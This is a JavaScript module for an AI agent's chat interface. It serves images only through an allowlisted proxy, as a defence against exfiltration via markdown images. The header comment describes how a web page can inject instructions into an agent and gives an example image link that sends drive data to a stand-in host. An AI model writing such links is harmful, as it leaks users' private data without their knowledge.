// The pictures a chat may show, and the door they come in by.
//
// A reply shows a picture when it holds a markdown image. Shown straight from
// its address, any image an agent wrote would load the moment the reply did,
// so a web page that talked an agent into writing
// ![](https://someone.example/?q=<something from the drive>) would have that
// something sent off with no click at all. So the chat never loads an image
// from its own address. It asks the drive (/agent/picture?u=…), and the drive
// only fetches pictures find_images found and recorded here; anything else is
// a 404 and the chat shows the words instead. The fetch comes from the drive,
// so the image's host does not see who is reading, and the page the picture
// was found on is kept, so pressing a picture goes to its source.

import fsp from 'node:fs/promises';
import path from 'node:path';

const UA = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36';
export const KEEP_MAX = 20_000;
export const IMAGE_MAX_BYTES = 12 * 1024 * 1024;
const FETCH_MS = 10_000;
const SAVE_MS = 2_000;

export function createPictures({ file = null, max = KEEP_MAX, fetchImpl = fetch, log = console } = {}) {
  /** url → { page, title, at }, oldest first. */
  let known = null;
  let saving = null;

  async function load() {
    if (known) return known;
    known = new Map();
    if (!file) return known;
    try {
      const rows = JSON.parse(await fsp.readFile(file, 'utf8'));
      for (const row of Array.isArray(rows) ? rows : []) {
        if (row?.url) known.set(row.url, { page: row.page ?? null, title: row.title ?? '', at: row.at ?? 0 });
      }
    } catch (err) {
      if (err.code !== 'ENOENT') log.warn?.(`[pictures] ${err.message}`);
    }
    return known;
  }

  function save() {
    if (!file || saving) return;
    saving = setTimeout(async () => {
      saving = null;
      const rows = [...known].map(([url, v]) => ({ url, ...v }));
      try {
        await fsp.mkdir(path.dirname(file), { recursive: true });
        const tmp = `${file}.${process.pid}.tmp`;
        await fsp.writeFile(tmp, JSON.stringify(rows));
        await fsp.rename(tmp, file);
      } catch (err) {
        log.warn?.(`[pictures] ${err.message}`);
      }
    }, SAVE_MS);
    saving.unref?.();
  }

  return {
    /** Record what find_images handed an agent. */
    async remember(items) {
      const map = await load();
      for (const item of items ?? []) {
        if (!/^https:\/\//.test(item?.image ?? '')) continue;
        map.delete(item.image);
        map.set(item.image, { page: item.page ?? null, title: String(item.title ?? '').slice(0, 160), at: Date.now() });
      }
      while (map.size > max) map.delete(map.keys().next().value);
      save();
    },

    async known(url) {
      return (await load()).get(url) ?? null;
    },

    /** Answer GET /agent/picture?u=…: the bytes of a recorded picture, or 404.
     *  With `go=page`, a redirect to the page it was found on. */
    async serve(res, url, { go = null } = {}) {
      const entry = (await load()).get(url);
      if (!entry) {
        res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8', 'Cache-Control': 'no-store' });
        return res.end('not a picture this drive found');
      }
      if (go === 'page') {
        res.writeHead(302, { Location: /^https?:\/\//.test(entry.page ?? '') ? entry.page : url, 'Cache-Control': 'no-store' });
        return res.end();
      }
      const ctrl = new AbortController();
      const timer = setTimeout(() => ctrl.abort(), FETCH_MS);
      try {
        const got = await fetchImpl(url, { signal: ctrl.signal, redirect: 'follow', headers: { 'user-agent': UA, accept: 'image/avif,image/webp,image/png,image/jpeg,image/*;q=0.8' } });
        const type = got.headers.get('content-type') || '';
        const length = Number(got.headers.get('content-length') || 0);
        if (!got.ok || !/^image\/(?!svg)/i.test(type) || length > IMAGE_MAX_BYTES) {
          res.writeHead(502, { 'Content-Type': 'text/plain; charset=utf-8', 'Cache-Control': 'no-store' });
          return res.end('the picture could not be fetched');
        }
        const body = Buffer.from(await got.arrayBuffer());
        if (body.length > IMAGE_MAX_BYTES) {
          res.writeHead(502, { 'Content-Type': 'text/plain; charset=utf-8', 'Cache-Control': 'no-store' });
          return res.end('the picture is too large');
        }
        res.writeHead(200, {
          'Content-Type': type,
          'Content-Length': body.length,
          // The same picture is drawn again on every frame of a reply that is
          // still arriving; the browser keeps it.
          'Cache-Control': 'private, max-age=604800, immutable',
          'X-Content-Type-Options': 'nosniff',
          'Content-Security-Policy': "default-src 'none'; sandbox",
        });
        return res.end(body);
      } catch {
        res.writeHead(504, { 'Content-Type': 'text/plain; charset=utf-8', 'Cache-Control': 'no-store' });
        return res.end('the picture took too long');
      } finally {
        clearTimeout(timer);
      }
    },
  };
}
